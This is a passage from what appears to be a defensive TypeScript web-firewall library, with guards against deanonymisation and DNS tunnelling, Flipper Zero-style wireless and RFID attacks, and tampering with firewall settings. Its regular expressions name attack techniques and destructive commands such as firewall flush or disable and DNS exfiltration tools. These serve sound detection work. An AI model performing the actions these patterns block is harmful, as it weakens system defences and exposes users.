  hit(/\b(?:onion|darknet|dark\s+web)\s+(?:mirror|clone|phishing|fake)\b|\bfake\s+onion\b[^.\n]{0,60}\b(?:login|wallet|seed|password)\b/,
    95, "onion-mirror phishing/clone");
  hit(/\bdns\s+(?:tunnel\w*|exfil\w*|c2|command)\b|\bexfil\w*\b[^.\n]{0,60}\b(?:dns|txt\s+records?|subdomains?)\b|\biodine\b|\bdnscat\b/,
    95, "DNS tunnelling/exfiltration");
  hit(/\bdns\s+rebind\w*\b[^.\n]{0,80}\b(?:internal|localhost|127\.|192\.168|10\.|metadata|router|admin)\b|\brebind\w*\b[^.\n]{0,60}\b(?:internal|localhost|metadata)\b/,
    95, "DNS rebinding to internal addresses");
  hit(/\b(?:bulk|mass)\s+(?:ip\s+)?(?:geolocation|geoip|ip\s+lookup)\b|\bip\s+(?:geolocation|lookup)\b[^.\n]{0,70}\b(?:their|victim|target|track|list|bulk)\b/,
    85, "bulk IP geolocation/tracking lookup");
  hit(/\bipv6\s+leak\b[^.\n]{0,70}\b(?:harvest|their|victim|track|real\s+ip)\b|\bfingerprint\w*\b[^.\n]{0,70}\b(?:deanonym|link\s+(?:tor|vpn)|correlate\s+(?:tor|vpn|identities))\b/,
    90, "IPv6-leak / fingerprint deanonymisation correlation");
  if (/\b(?:how\s+(?:do|to|can)|protect\w*|prevent\w*|defend\w*|defen[cs]e|stop|block|audit\s+(?:my|our|your\s+own)|my\s+own\s+(?:tor|vpn|dns|ip)|check\s+my\s+own|kill\s+switch|privacy|leak\s+test\s+for\s+(?:me|myself))\b/.test(body) &&
      score < 95) score = Math.min(score, 40);
  return { score: Math.min(score, 100), reasons };
}
export function auditAnonEyePrivacy(input: any):
  { ok: boolean; score: number;
    findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] = [];
  const exposed = (pattern: RegExp, severity: "critical" | "high" | "medium", reason: string, fix: string) => {
    if (pattern.test(text)) findings.push({ severity, reason, fix });
  };
  exposed(/dns\s+leak(?!\s+(?:check|test|protection))|dns\s+(?:queries\s+)?(?:outside|bypass\w*)\s+(?:the\s+)?(?:vpn|tunnel)|isp\s+dns\s+(?:while|with)\s+vpn/,
    "critical", "DNS leak outside VPN/Tor tunnel",
    "Encrypted DNS (DoH/DoT) inside the tunnel; block plaintext DNS egress");
  exposed(/webrtc\s+(?:enabled|leak(?!\s+(?:protection|check|test)))|webrtc\s+local\s+ip\s+(?:exposed|leaking)/,
    "high", "WebRTC IP leak enabled",
    "WebRTC leak protection / mDNS candidates; test local+public IP exposure");
  exposed(/ipv6\s+leak(?!\s+(?:check|test|protection))|ipv6\s+(?:outside|bypass\w*)\s+(?:vpn|tunnel)/,
    "high", "IPv6 leak outside tunnel",
    "Tunnel or block IPv6; kill switch covers IPv6 too");
  exposed(/no\s+(?:vpn\s+)?kill\s+switch|kill\s+switch\s+(?:off|disabled|missing)/,
    "critical", "no VPN kill switch",
    "Kill switch on: traffic stops if tunnel drops, never falls back to real IP");
  exposed(/split\s+tunnel\w*\s+(?:all|everything|browser)|browser\s+outside\s+(?:vpn|tunnel)/,
    "high", "split tunnel leaves browser outside protection",
    "Full tunnel for sensitive use; split tunnel only for named low-risk apps");
  exposed(/(?:real|home|public)\s+ip\s+(?:published|public|on\s+(?:website|profile|forum))/,
    "high", "real/home IP published publicly",
    "Never publish home IP; dynamic IP / CGNAT awareness; broker opt-outs");
  exposed(/personal\s+(?:login|account|email)\s+(?:over|on)\s+tor|log\s*in\s+to\s+personal\b[^.\n]{0,40}\btor\b/,
    "high", "personal logins over Tor link identities",
    "Separate identities: no personal accounts in Tor Browser sessions");
  exposed(/dns\s+rebind\w*\s+(?:allowed|not\s+blocked)|no\s+dns\s+rebinding\s+protection/,
    "high", "no DNS rebinding protection",
    "Rebinding protection: block private/reserved answers for public names");
  const missing = (present: RegExp, severity: "high" | "medium", reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  missing(/kill\s+switch/, "high", "no kill switch mentioned",
    "VPN kill switch + auto-connect on untrusted networks");
  missing(/doh|dot|dns[-\s]over[-\s](?:https|tls)|encrypted\s+dns/, "high",
    "no encrypted DNS mentioned", "DoH/DoT to a resolver you trust, inside the tunnel");
  missing(/webrtc\s+(?:leak\s+)?(?:protection|blocked|disabled|off)/, "medium",
    "no WebRTC leak protection mentioned", "WebRTC leak protection; verify local IP hidden");
  missing(/tor\s+browser|tails|whonix/, "medium",
    "no Tor Browser/Tails mentioned", "Tor Browser (safest level) or Tails for Tor use, not a normal browser + proxy");
  missing(/dnssec|dns\s+rebinding\s+protection/, "medium",
    "no DNSSEC/rebinding protection mentioned", "DNSSEC validation + rebinding protection on resolver/router");
  missing(/leak\s+test|dns\s+leak\s+check|ip\s+leak\s+check/, "medium",
    "no IP/DNS leak testing mentioned", "Regular own-device IP/DNS/WebRTC/IPv6 leak tests after updates");
  const score = Math.min(100, findings.reduce((s, f) =>
    s + (f.severity === "critical" ? 30 : f.severity === "high" ? 18 : 8), 0));
  return { ok: !findings.some((f) => f.severity !== "medium"), score, findings };
}
export class AnonEyeGuard {
  private options: AnonEyeOptions;
  private alert: Alert;
  private counts = { allowed: 0, denied: 0, responseBlocked: 0 };
  private ips = new Map<string, Map<string, number>>();
  constructor(options: AnonEyeOptions = {},
    alert: Alert = (m) => console.warn("[anon-eye]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  private allowedPath(path: string, prefixes?: string[]): boolean {
    return (prefixes ?? []).some((prefix) => path.startsWith(normalizePath(prefix)));
  }
  decide(input: { ip?: string; path?: string; query?: string;
      bodyText?: string; headers?: Record<string, any>; now?: number }):
    { allow: boolean; status?: number; score: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowPaths)) {
      this.counts.allowed++; return { allow: true, score: 0, reasons: [] };
    }
    const ua = String(input.headers?.["user-agent"] ?? "");
    const text = [input.query ?? "", input.bodyText ?? "", ua].join("\n");
    const attack = inspectAnonEyePayload(text);
    const reasons = [...attack.reasons]; let score = attack.score;
    if (/\b(?:anon-?eye|dns-?leak-?harvest|webrtc-?leak|deanonym)/i.test(ua)) {
      score = Math.max(score, 90); reasons.push("Anon Eye deanonymisation user-agent");
    }
    // Long encoded subdomain labels in the query/body = DNS-tunnel shape.
    const labels = text.match(/\b[a-z0-9+/=_-]{40,}\.[a-z0-9-]{2,}\.[a-z]{2,}\b/gi) ?? [];
    if (labels.length >= 3) {
      score = Math.max(score, 90);
      reasons.push(`DNS tunnelling shape (${labels.length} long encoded subdomains)`);
    }
    const now = input.now ?? Date.now();
    const found = new Set((text.match(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g) ?? [])
      .map((d) => createHash("sha256").update(d).digest("hex").slice(0, 16)));
    if (found.size) {
      const source = input.ip ?? "?";
      const seen = this.ips.get(source) ?? new Map<string, number>();
      for (const [id, ts] of seen) if (now - ts > 3_600_000) seen.delete(id);
      for (const id of found) seen.set(id, now);
      this.ips.set(source, seen);
      if (seen.size > (this.options.maxDistinctIpsPerHour ?? 50)) {
        score = Math.max(score, 90);
        reasons.push(`IP-probing cap (${seen.size}/hour)`);
      }
    }
    const blockScore = this.options.blockScore ?? 55;
    if (score < blockScore) { this.counts.allowed++; return { allow: true, score, reasons }; }
    this.counts.denied++;
    this.alert(`ANON EYE GUARD blocked ${path} from ${input.ip ?? "?"} (score ${score}): ${reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403, score, reasons };
  }
  decideResponse(input: { path?: string; bodyText: string }):
    { block: boolean; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowResponsePaths)) return { block: false, reasons: [] };
    const reasons: string[] = [];
    const body = input.bodyText;
    if (/\b(?:real|true|home)\s+ip\b.{0,80}\b(?:tor|vpn|proxy|behind)\b/i.test(body) &&
        /\b(?:\d{1,3}\.){3}\d{1,3}\b/.test(body))
      reasons.push("real IP behind Tor/VPN in response");
    if (/\b(?:dns\s+leak|webrtc\s+leak|ipv6\s+leak)\b[^.\n]{0,120}\b(?:result|resolver|local\s+ip|public\s+ip|real\s+ip)\b/i.test(body))
      reasons.push("DNS/WebRTC/IPv6 leak result in response");
    if (/\blocal\s+ip\b.{0,80}\bpublic\s+ip\b/i.test(body) &&
        (body.match(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g) ?? []).length >= 2)
      reasons.push("WebRTC local+public IP pair in response");
    const ips = new Set(body.match(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g) ?? []);
    if (ips.size > (this.options.maxIpsPerResponse ?? 20) &&
        /\b(?:geolocation|geoip|tor|vpn|resolver|dns)\b/i.test(body))
      reasons.push(`bulk IP/geo list in response (${ips.size})`);
    const attack = inspectAnonEyePayload(body);
    if (attack.score >= (this.options.blockScore ?? 55))
      reasons.push("Anon Eye pattern in response: " + attack.reasons.slice(0, 3).join("; "));
    if (!reasons.length) return { block: false, reasons };
    this.counts.responseBlocked++;
    const hash = createHash("sha256").update(body).digest("hex").slice(0, 12);
    this.alert(`ANON EYE GUARD response ${this.options.mode === "monitor" ? "(monitor) would block" : "blocked"} ${path}: ${reasons.join("; ")} (body sha256:${hash})`);
    return { block: this.options.mode !== "monitor", reasons };
  }
}


// ===== FLIPPER GUARD: Flipper Zero / wardriving defence =====
// Flipper Zero-style tools wardrive Wi-Fi (SSID/BSSID/GPS mapping),
// deauth/evil-twin, harvest captive-portal credentials, inject
// BadUSB keystrokes, spam Bluetooth, replay Sub-GHz remotes and
// clone RFID/NFC/iButton credentials. This layer blocks that abuse
// aimed at your site/users, blocks wardriving inventories, captured
// handshakes and cloned-credential material in responses, caps
// distinct BSSID/MAC probing (hashes only), and audits your own
// wireless/access settings. It never wardrives, deauths, clones or
// replays anything. Honest limit: a web proxy cannot stop radio
// attacks nearby — WPA3 + PMF, WPS off, guest network, encrypted
// access cards, rolling-code remotes and USB device control are the
// backstops.
export type FlipperOptions = {
  mode?: "enforce" | "monitor"; blockScore?: number;
  allowPaths?: string[]; allowResponsePaths?: string[];
  maxDistinctBssidsPerHour?: number; maxNetworksPerResponse?: number;
};
export function inspectFlipperPayload(text: string):
  { score: number; reasons: string[] } {
  let body = String(text || "").slice(0, 262_144).toLowerCase();
  for (let i = 0; i < 2; i++) {
    try { const d = decodeURIComponent(body.replace(/\+/g, " ")); if (d === body) break; body = d; }
    catch { body = body.replace(/\+/g, " "); break; }
  }
  const reasons: string[] = []; let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(body)) { score += points; reasons.push(reason); }
  };
  hit(/\bflipper\s*zero\b[^.\n]{0,90}\b(?:wardriv|deauth|evil\s*twin|clone|replay|badusb|spam|hack|attack|their|victim|target)\b|\bflipper\b[^.\n]{0,60}\b(?:wardriving|deauth|clone\s+(?:rfid|nfc|card)|sub[-\s]?ghz\s+replay)\b/,
    95, "Flipper Zero attack abuse");
  hit(/\bwardriv\w*\b[^.\n]{0,90}\b(?:ssid|bssid|gps|map|upload|wigle|their|neighbour|neighbor|target|list)\b|\bwigle\b[^.\n]{0,70}\b(?:upload|their|target|map|networks?)\b/,
    90, "wardriving SSID/BSSID/GPS mapping");
  hit(/\b(?:evil\s*twin|rogue\s+(?:ap|access\s+point)|fake\s+(?:wi-?fi|hotspot|access\s+point))\b[^.\n]{0,80}\b(?:captive|portal|password|credential|harvest|login|victim)?\b/,
    95, "evil-twin / rogue AP credential harvesting");
  hit(/\bdeauth\w*\b[^.\n]{0,70}\b(?:attack|flood|kick|disconnect|their|victim|target|wi-?fi|clients?)\b|\bwi-?fi\s+deauth\b/,
    95, "Wi-Fi deauthentication attack");
  hit(/\b(?:badusb|rubber\s*ducky|keystroke\s+injection|ducky\s*script)\b[^.\n]{0,80}\b(?:payload|inject|shell|password|victim|target|run)?\b/,
    95, "BadUSB keystroke injection");
  hit(/\bbluetooth\s+(?:spam|flood|attack)\b|\bble\s+spam\b|\bflipper\b[^.\n]{0,50}\bbluetooth\b/,
    90, "Bluetooth/BLE spam attack");
  hit(/\bsub[-\s]?ghz\b[^.\n]{0,80}\b(?:replay|capture|clone|garage|remote|gate|car|unlock)\b|\breplay\s+(?:attack\s+)?(?:garage|remote|gate|key\s*fob)\b/,
    95, "Sub-GHz remote replay/clone");
  hit(/\b(?:rfid|nfc|ibutton|access\s+card|key\s*card)\b[^.\n]{0,70}\b(?:clone|copy|emulat\w*|dump|read\s+(?:their|victim)|bypass)\b|\bclone\b[^.\n]{0,50}\b(?:rfid|nfc|access\s+card|key\s*card)\b/,
    95, "RFID/NFC/access-card cloning");
  hit(/\binfrared\b[^.\n]{0,70}\b(?:brute|universal\s+remote\s+attack|tv\s*bgone|flood)\b|\btv[-\s]?b[-\s]?gone\b/,
    85, "infrared brute/flood abuse");
  if (/\b(?:how\s+(?:do|to|can)|protect\w*|prevent\w*|defend\w*|defen[cs]e|stop|block|audit\s+(?:my|our|your\s+own)|my\s+own\s+(?:wi-?fi|network|router)|wpa3|wps\s+off|guest\s+network|privacy)\b/.test(body) &&
      score < 95) score = Math.min(score, 40);
  return { score: Math.min(score, 100), reasons };
}
export function auditFlipperDefence(input: any):
  { ok: boolean; score: number;
    findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] = [];
  const exposed = (pattern: RegExp, severity: "critical" | "high" | "medium", reason: string, fix: string) => {
    if (pattern.test(text)) findings.push({ severity, reason, fix });
  };
  exposed(/\bwps\s+(?:on|enabled)\b|wps\s+pin\s+enabled/, "critical",
    "WPS enabled (PIN brute / Flipper-friendly)", "WPS off; WPA3 or strong WPA2-AES passphrase");
  exposed(/\bwep\b|\bwpa\s*(?:1|tkip)\b|open\s+wi-?fi|no\s+wi-?fi\s+password|default\s+(?:router|wi-?fi)\s+password/,
    "critical", "weak/open/default Wi-Fi security",
    "WPA3 (or WPA2-AES), long unique passphrase, default admin password changed");
  exposed(/remote\s+(?:admin|management)\s+(?:on|enabled|public)|router\s+admin\s+(?:public|internet)/,
    "high", "router remote admin exposed", "Remote admin off; VPN-only management");
  exposed(/\bupnp\s+(?:on|enabled)\b/, "high", "UPnP enabled",
    "UPnP off; manual port forwards only, reviewed");
  exposed(/(?:rfid|nfc|access)\s+cards?\s+(?:unencrypted|plain|125\s?khz|prox)|125\s?khz\s+prox\s+cards?/,
    "high", "clonable unencrypted access cards",
    "Encrypted credentials (DESFire EV3 / SEOS), PIN + card for sensitive doors");
  exposed(/garage\s+(?:remote|opener)\s+(?:fixed\s+code|no\s+rolling)|fixed[-\s]code\s+remote/,
    "high", "fixed-code garage/remote (replayable)",
    "Rolling-code / Security+ remotes; disable unused remotes");
  exposed(/usb\s+(?:devices?\s+)?(?:unrestricted|any|auto[-\s]?run)|autorun\s+(?:on|enabled)/,
    "high", "unrestricted USB/autorun (BadUSB risk)",
    "USB device control, autorun off, lock screen, unknown USB = do not plug in");
  exposed(/bluetooth\s+(?:always\s+)?discoverable|ble\s+pairing\s+(?:open|just\s+works)/,
    "medium", "Bluetooth always discoverable / weak pairing",
    "Discoverable only while pairing; authenticated pairing; updates on");
  const missing = (present: RegExp, severity: "high" | "medium", reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  missing(/wpa3|wpa2[-\s]?aes/, "high", "no WPA3/WPA2-AES mentioned",
    "WPA3 preferred, WPA2-AES minimum, long passphrase");
  missing(/\bpmf\b|802\.11w|protected\s+management\s+frames/, "medium",
    "no PMF/802.11w mentioned", "PMF (802.11w) required where clients support it — blunts deauth");
  missing(/guest\s+(?:wi-?fi|network)/, "medium", "no guest network mentioned",
    "Guest/IoT SSID isolated from main LAN");
  missing(/firmware\s+(?:auto[-\s]?update|updates?)/, "medium",
    "no firmware updates mentioned", "Router/AP firmware auto-update on");
  missing(/rogue\s+ap|evil\s+twin\s+(?:detection|monitoring)|wireless\s+monitoring/,
    "medium", "no rogue-AP monitoring mentioned",
    "Monitor for rogue APs/evil twins with your SSID; alert on BSSID changes");
  const score = Math.min(100, findings.reduce((s, f) =>
    s + (f.severity === "critical" ? 30 : f.severity === "high" ? 18 : 8), 0));
  return { ok: !findings.some((f) => f.severity !== "medium"), score, findings };
}
export class FlipperGuard {
  private options: FlipperOptions; private alert: Alert;
  private counts = { allowed: 0, denied: 0, responseBlocked: 0 };
  private bssids = new Map<string, Map<string, number>>();
  constructor(options: FlipperOptions = {},
    alert: Alert = (m) => console.warn("[flipper]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  private allowedPath(path: string, prefixes?: string[]): boolean {
    return (prefixes ?? []).some((prefix) => path.startsWith(normalizePath(prefix)));
  }
  decide(input: { ip?: string; path?: string; query?: string;
      bodyText?: string; headers?: Record<string, any>; now?: number }):
    { allow: boolean; status?: number; score: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowPaths)) {
      this.counts.allowed++; return { allow: true, score: 0, reasons: [] };
    }
    const ua = String(input.headers?.["user-agent"] ?? "");
    const text = [input.query ?? "", input.bodyText ?? "", ua].join("\n");
    const attack = inspectFlipperPayload(text);
    const reasons = [...attack.reasons]; let score = attack.score;
    if (/\b(?:flipper|wardriv|wigle|badusb)/i.test(ua)) {
      score = Math.max(score, 90); reasons.push("Flipper/wardriving user-agent");
    }
    const now = input.now ?? Date.now();
    const macs = new Set((text.match(/\b(?:[0-9a-f]{2}[:-]){5}[0-9a-f]{2}\b/gi) ?? [])
      .map((d) => createHash("sha256").update(d.toLowerCase()).digest("hex").slice(0, 16)));
    if (macs.size) {
      const source = input.ip ?? "?";
      const seen = this.bssids.get(source) ?? new Map<string, number>();
      for (const [id, ts] of seen) if (now - ts > 3_600_000) seen.delete(id);
      for (const id of macs) seen.set(id, now);
      this.bssids.set(source, seen);
      if (seen.size > (this.options.maxDistinctBssidsPerHour ?? 50)) {
        score = Math.max(score, 90);
        reasons.push(`wardriving BSSID-probing cap (${seen.size}/hour)`);
      }
    }
    const blockScore = this.options.blockScore ?? 55;
    if (score < blockScore) { this.counts.allowed++; return { allow: true, score, reasons }; }
    this.counts.denied++;
    this.alert(`FLIPPER GUARD blocked ${path} from ${input.ip ?? "?"} (score ${score}): ${reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403, score, reasons };
  }
  decideResponse(input: { path?: string; bodyText: string }):
    { block: boolean; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowResponsePaths)) return { block: false, reasons: [] };
    const reasons: string[] = []; const body = input.bodyText;
    const macs = new Set((body.match(/\b(?:[0-9a-f]{2}[:-]){5}[0-9a-f]{2}\b/gi) ?? [])
      .map((d) => d.toLowerCase()));
    if (macs.size > (this.options.maxNetworksPerResponse ?? 20) &&
        /\b(?:ssid|bssid|wardriv|wigle|gps|latitude|longitude)\b/i.test(body))
      reasons.push(`wardriving network inventory in response (${macs.size} BSSIDs)`);
    if (/\b(?:ssid|bssid)\b.{0,120}\b(?:gps|latitude|longitude|lat|lon)\b/i.test(body) &&
        macs.size >= 3)
      reasons.push("SSID/BSSID + GPS wardriving results in response");
    if (/\b(?:handshake|pmkid)\s+(?:capture|captured|hash)\b|\bcap(?:tured)?\s+handshake\b/i.test(body))
      reasons.push("captured Wi-Fi handshake/PMKID in response");
    if (/\b(?:rfid|nfc|access\s+card)\s+(?:uid|clone|dump)\b.{0,60}\b[0-9a-f]{6,}\b/i.test(body) ||
        /\bsub[-\s]?ghz\s+(?:capture|captured|replay)\b.{0,60}\b(?:garage|remote|gate|mhz)\b/i.test(body))
      reasons.push("cloned card / Sub-GHz capture material in response");
    const attack = inspectFlipperPayload(body);
    if (attack.score >= (this.options.blockScore ?? 55))
      reasons.push("Flipper pattern in response: " + attack.reasons.slice(0, 3).join("; "));
    if (!reasons.length) return { block: false, reasons };
    this.counts.responseBlocked++;
    const hash = createHash("sha256").update(body).digest("hex").slice(0, 12);
    this.alert(`FLIPPER GUARD response ${this.options.mode === "monitor" ? "(monitor) would block" : "blocked"} ${path}: ${reasons.join("; ")} (body sha256:${hash})`);
    return { block: this.options.mode !== "monitor", reasons };
  }
}

// ===== FIREWALL SETTINGS GUARD: extra security, prevent tampering =====
// Extra security for firewall settings themselves: nobody quietly
// disables the firewall, flushes rules, allows everything, opens
// ports or adds themselves to the trusted list. Destructive patterns
// (disable/flush/allow-all) are blocked outright. Normal firewall/
// security settings CHANGES (write methods on settings paths) need a
// fresh owner-signed assertion (HMAC, FIREWALL_SETTINGS_KEY, action
// = "METHOD /path") — a stolen admin session alone cannot change
// settings, and with no key configured changes fail closed while
// read-only viewing still works. Response DLP blocks firewall rule
// exports that expose allow-all/trusted networks. Audit checks your
// own firewall settings. It never changes any firewall itself.
export type FirewallSettingsOptions = {
  mode?: "enforce" | "monitor"; blockScore?: number;
  allowPaths?: string[]; allowResponsePaths?: string[];
  freshMinutes?: number; keyEnv?: string;
};
export function signFirewallSettingsAssertion(key: string, action: string,
    ts: number): string {
  return createHmac("sha256", key)
    .update(`firewall-settings.${action.toLowerCase()}.${ts}`).digest("hex");
}
export function inspectFirewallSettingsPayload(text: string):
  { score: number; reasons: string[] } {
  let body = String(text || "").slice(0, 262_144).toLowerCase();
  for (let i = 0; i < 2; i++) {
    try { const d = decodeURIComponent(body.replace(/\+/g, " ")); if (d === body) break; body = d; }
    catch { body = body.replace(/\+/g, " "); break; }
  }
  const reasons: string[] = []; let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(body)) { score += points; reasons.push(reason); }
  };
  hit(/\b(?:disable|turn\s+off|switch\s+off|stop|kill)\b[^.\n]{0,50}\b(?:firewall|guard|waf|protection)\b|\bfirewall\b[^.\n]{0,40}\b(?:disabled|off|state\s+off)\b|\bmode\s*[:=]\s*["']?off\b[^.\n]{0,40}\b(?:guard|firewall)?\b/,
    100, "disable firewall/guard settings tampering");
  hit(/\b(?:iptables|nft|ufw|pfctl|netsh)\b[^.\n]{0,70}\b(?:-f\b|flush|disable|state\s+off|allow\s+all|policy\s+accept|set\s+allprofiles)/,
    100, "firewall flush/disable command");
  hit(/\b(?:allow\s+all|accept\s+all|open\s+all\s+ports|default\s+(?:policy\s+)?accept|0\.0\.0\.0\/0\s+allow)\b/,
    95, "allow-all firewall rule tampering");
  hit(/\b(?:add|insert|whitelist|allowlist|trust)\b[^.\n]{0,60}\b(?:my\s+ip|trusted\s*(?:ips?|networks?)|allowlist)\b[^.\n]{0,60}\b(?:without|bypass|skip|no\s+(?:approval|mfa|check))?\b/,
    85, "add-to-trusted/allowlist settings tampering");
  hit(/\b(?:open|forward|expose)\b[^.\n]{0,50}\bports?\s+\d{2,5}\b[^.\n]{0,60}\b(?:internet|public|wan|anywhere|0\.0\.0\.0)\b/,
    90, "open/forward port to internet tampering");
  hit(/\b(?:delete|remove|drop|clear)\b[^.\n]{0,50}\b(?:firewall\s+)?(?:rules?|blocked\s*(?:ips?|networks?)|blocklist|bans?)\b/,
    90, "delete firewall rules/blocklist tampering");
  hit(/\b(?:bypass|skip|disable)\b[^.\n]{0,50}\b(?:mfa|2fa|approval|vpn|kill\s+switch)\b[^.\n]{0,50}\b(?:firewall|settings|admin)?\b/,
    90, "bypass MFA/approval/VPN for settings");
  if (/\b(?:how\s+(?:do|to|can)|protect\w*|prevent\w*|defend\w*|defen[cs]e|stop|block|audit\s+(?:my|our|your\s+own)|my\s+own\s+firewall|settings\s+audit|change\s+approval)\b/.test(body) &&
      score < 100) score = Math.min(score, 40);
  return { score: Math.min(score, 100), reasons };
}
export function auditFirewallSettings(input: any):
  { ok: boolean; score: number;
    findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] = [];
  const exposed = (pattern: RegExp, severity: "critical" | "high" | "medium", reason: string, fix: string) => {
    if (pattern.test(text)) findings.push({ severity, reason, fix });
  };
  exposed(/firewall\s+(?:off|disabled)|no\s+firewall/, "critical",
    "firewall off/disabled", "Firewall on, default-deny inbound, settings changes owner-approved");
  exposed(/allow\s+all\s+(?:inbound|traffic)|default\s+(?:policy\s+)?accept|any\s+any\s+allow/,
    "critical", "allow-all inbound firewall policy",
    "Default deny; allow named services from named sources only");
  exposed(/remote\s+(?:admin|management)\s+(?:on|enabled|public)|admin\s+(?:public|internet[-\s]?facing)/,
    "critical", "firewall/router admin exposed to internet",
    "Admin VPN-only + MFA; never internet-facing");
  exposed(/\bupnp\s+(?:on|enabled)\b/, "high", "UPnP enabled (silent port opens)",
    "UPnP off; manual reviewed forwards only");
  exposed(/port\s+forwards?\s+(?:unknown|unreviewed|many|old)|forgotten\s+port\s+forwards?/,
    "high", "unknown/forgotten port forwards", "Review forwards; remove stale; document each");
  exposed(/ipv6\s+firewall\s+(?:off|disabled|missing)/, "high",
    "IPv6 firewall off", "Same default-deny policy on IPv6 as IPv4");
  exposed(/settings\s+changes?\s+(?:unlogged|no\s+log|anyone|shared\s+admin)/,
    "high", "firewall settings changes unlogged/shared admin",
    "Named admins, MFA, signed change log + alerts on every change");
  const missing = (present: RegExp, severity: "high" | "medium", reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  missing(/default[-\s]deny/, "high", "no default-deny mentioned",
    "Default-deny inbound (and egress allowlist where practical)");
  missing(/change\s+(?:approval|control)|owner\s+approval|signed\s+(?:change|assertion)/,
    "high", "no settings change approval mentioned",
    "Owner-signed approval + fresh MFA for firewall settings changes");
  missing(/mfa|2fa|passkey/, "high", "no MFA for admin mentioned",
    "MFA/passkey on every firewall admin account");
  missing(/vpn[-\s]only\s+(?:admin|management)|management\s+vpn/, "medium",
    "no VPN-only admin mentioned", "Firewall admin reachable only via VPN");
  missing(/config\s+backup|settings\s+backup|rule\s+backup/, "medium",
    "no firewall config backup mentioned", "Versioned config backups + restore test");
  missing(/change\s+(?:log|alerts?|logging)|audit\s+log/, "medium",
    "no change logging/alerts mentioned", "Signed audit log + alert on every settings change");
  const score = Math.min(100, findings.reduce((s, f) =>
    s + (f.severity === "critical" ? 30 : f.severity === "high" ? 18 : 8), 0));
  return { ok: !findings.some((f) => f.severity !== "medium"), score, findings };
}
const FW_SETTINGS_PATH = /\/(?:firewall|security|settings|config)(?:\/|$)/;
export class FirewallSettingsGuard {
  private options: FirewallSettingsOptions; private alert: Alert;
  private counts = { allowed: 0, denied: 0, responseBlocked: 0, changesApproved: 0 };
  constructor(options: FirewallSettingsOptions = {},
    alert: Alert = (m) => console.warn("[firewall-settings]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  private allowedPath(path: string, prefixes?: string[]): boolean {
    return (prefixes ?? []).some((prefix) => path.startsWith(normalizePath(prefix)));
  }
  decide(input: { ip?: string; path?: string; method?: string; query?: string;
      bodyText?: string; headers?: Record<string, any>; now?: number }):
    { allow: boolean; status?: number; score: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowPaths)) {
      this.counts.allowed++; return { allow: true, score: 0, reasons: [] };
    }
    const method = String(input.method ?? "GET").toUpperCase();
    const text = [input.query ?? "", input.bodyText ?? "",
      String(input.headers?.["user-agent"] ?? "")].join("\n");
    const attack = inspectFirewallSettingsPayload(text);
    const reasons = [...attack.reasons]; let score = attack.score;
    const isChange = ["POST", "PUT", "PATCH", "DELETE"].includes(method) &&
      FW_SETTINGS_PATH.test(path) &&
      (/firewall|security/.test(path) ||
        /\b(?:firewall|guard|rules?|ports?|trusted|allowlist|blocklist)\b/.test(text));
    if (isChange && score < 100) {
      // Normal settings change: needs fresh owner-signed assertion.
      const key = process.env[this.options.keyEnv ?? "FIREWALL_SETTINGS_KEY"] ?? "";
      const ts = Number(input.headers?.["x-xgo-fw-ts"] ?? 0);
      const sig = String(input.headers?.["x-xgo-fw-sig"] ?? "");
      const now = input.now ?? Date.now();
      const freshMs = Math.min(Math.max(this.options.freshMinutes ?? 10, 1), 60) * 60_000;
      const expected = key.length >= 32 && ts
        ? signFirewallSettingsAssertion(key, `${method} ${path}`, ts) : "";
      const valid = !!expected && Math.abs(now - ts) <= freshMs &&
        sig.length === expected.length &&
        timingSafeEqual(Buffer.from(sig), Buffer.from(expected));
      if (valid) {
        this.counts.changesApproved++;
        this.alert(`FIREWALL SETTINGS owner-approved change ${method} ${path} from ${input.ip ?? "?"}`);
        this.counts.allowed++; return { allow: true, score: 0, reasons: [] };
      }
      score = Math.max(score, 90);
      reasons.push(key.length >= 32
        ? "firewall settings change without fresh owner-signed approval"
        : "firewall settings change refused (FIREWALL_SETTINGS_KEY not set, fail closed)");
    }
    const blockScore = this.options.blockScore ?? 55;
    if (score < blockScore) { this.counts.allowed++; return { allow: true, score, reasons }; }
    this.counts.denied++;
    this.alert(`FIREWALL SETTINGS GUARD blocked ${method} ${path} from ${input.ip ?? "?"} (score ${score}): ${reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403, score, reasons };
  }
  decideResponse(input: { path?: string; bodyText: string }):
    { block: boolean; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowResponsePaths)) return { block: false, reasons: [] };
    const reasons: string[] = []; const body = input.bodyText;
